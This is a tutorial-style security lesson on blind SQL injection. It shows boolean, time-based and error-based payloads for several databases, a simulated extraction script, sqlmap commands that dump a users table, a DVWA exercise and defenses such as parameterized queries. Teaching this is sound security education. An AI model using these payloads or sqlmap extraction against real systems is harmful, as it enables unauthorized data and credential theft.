---
title: Blind SQL Injection & sqlmap
minutes: 25
---

Often an injectable query's results are never shown on the page. The app just answers *found* or *not found*, or the same page every time. The data can still be extracted, one yes/no question at a time. This is **blind SQL injection**.

## Boolean-based: ask yes/no questions

Suppose `/api/users/exists?email=…` returns `{"exists": true}` or `{"exists": false}`. The attacker adds a condition they control:

```text
ana@shop.lab' AND 1=1--   → exists: true     (the condition is true)
ana@shop.lab' AND 1=2--   → exists: false    (the condition is false)
```

Now any question about the database can be answered:

```text
ana@shop.lab' AND substr((SELECT password FROM users WHERE email='admin@shop.lab'),1,1) = 'S'--   → true
ana@shop.lab' AND substr((SELECT password FROM users WHERE email='admin@shop.lab'),2,1) = '3'--   → true
…
```

One character at a time, with a binary search over character codes (`> 'M'`?), it takes about 7 requests per character. A script extracts a 20-character password in 140 requests, a second or two.

```playground Extract a secret with yes/no questions
--- js
// Pretend server: it only ever says true or false.
const SECRET = 'S3cure!Admin';
let requests = 0;
function exists(injectedCondition) {          // models: WHERE email='ana' AND <condition>
  requests++;
  return injectedCondition(SECRET);
}

// The attacker's script: binary search on each character's code.
let found = '';
for (let pos = 0; ; pos++) {
  if (!exists((s) => s.length > pos)) break;  // AND length(password) > pos
  let lo = 32, hi = 126;
  while (lo < hi) {
    const mid = (lo + hi) >> 1;
    if (exists((s) => s.charCodeAt(pos) > mid)) lo = mid + 1; else hi = mid;
  }
  found += String.fromCharCode(lo);
  console.log(found.padEnd(SECRET.length, '·'));
}
console.log(`Extracted "${found}" in ${requests} requests, without ever seeing a query result.`);
```

## Time-based: when there isn't even a yes/no

If the response is identical either way, make the database **wait** when the answer is yes:

```sql
-- MySQL
' AND IF(substr(password,1,1)='S', SLEEP(3), 0)--
-- PostgreSQL
'; SELECT CASE WHEN (substr(password,1,1)='S') THEN pg_sleep(3) ELSE pg_sleep(0) END--
-- SQL Server
'; IF (SUBSTRING(password,1,1)='S') WAITFOR DELAY '0:0:3'--
```

A 3-second response means *yes*. It's slow, but it works against almost any injectable query.

## Error-based and out-of-band

- **Error-based:** some databases put data into error messages, e.g. a failed type conversion: `CAST((SELECT password FROM users LIMIT 1) AS int)` → *invalid input syntax for integer: "S3cure!Admin"*. Verbose errors turn blind SQLi into instant extraction, which is one more reason to never show database errors to users.
- **Out-of-band:** some databases can be made to send a DNS lookup or HTTP request to the attacker's server with data in it.

## Finding injection points

Try these and compare responses carefully (status, length, content, timing):

| Input | Looking for |
| --- | --- |
| `'` and `"` | A 500 error or changed response: a quote broke the syntax |
| `''` (two quotes) | Back to normal: strongly suggests string injection |
| `1 AND 1=1` vs `1 AND 1=2` | Different responses for a numeric parameter |
| `' AND '1'='1` vs `' AND '1'='2` | Different responses for a string parameter |
| `'||'` or `'+'` | String concatenation is accepted |
| `' AND SLEEP(3)--` | A delay |

## sqlmap

[sqlmap](https://sqlmap.org) automates detection and extraction. Save a request from Burp to a file, then:

```bash
sqlmap -r request.txt -p email --batch            # test the "email" parameter
sqlmap -r request.txt -p email --dbs               # list databases
sqlmap -r request.txt -p email -D shop --tables    # list tables
sqlmap -r request.txt -p email -D shop -T users --dump
```

:::warning sqlmap is noisy and powerful
It sends thousands of requests and can run stacked queries that change data. Use it only on targets you're authorized to test, and understand blind SQLi by hand first: in bug bounties, many programs ban automated scanners, and a manual proof with one harmless payload is what goes in the report.
:::

## The fix doesn't change

Blind or not, the vulnerability is the same and so is the fix: **parameterized queries**. Add, as defense in depth:

- **Least privilege:** the app's database user can't read tables it doesn't need, can't `DROP`, and can't run `xp_cmdshell` or `COPY … PROGRAM`.
- **Generic errors** to users, detailed ones only in server logs.
- **Monitoring:** hundreds of near-identical requests with odd characters are easy to spot.

:::exercise SQLi in DVWA
In DVWA at **Low**, use the *SQL Injection* page to list every user's password hash with a UNION. Then use *SQL Injection (Blind)* and extract the database version by hand with boolean conditions (at least the first three characters), before confirming with sqlmap.
:::

```quiz
? An endpoint returns the same page whether a user exists or not. How can an attacker still extract data?
- They can't
+ Time-based injection: make the database sleep when a condition is true
- By reading the error message
> Timing is a side channel that works even when the content never changes.

? Why does a binary search make blind extraction fast?
+ Each yes/no answer halves the possible characters, so about 7 requests find one printable character
- It reads several characters per request
- It avoids the WAF
> log2(95 printable characters) ≈ 7.

? Which defense in depth limits the damage of a SQLi bug the most?
- Hiding the URL of the endpoint
+ Running the app's database user with least privilege
- Using POST instead of GET
> If the app's account can't read the users table, injection can't either.
```
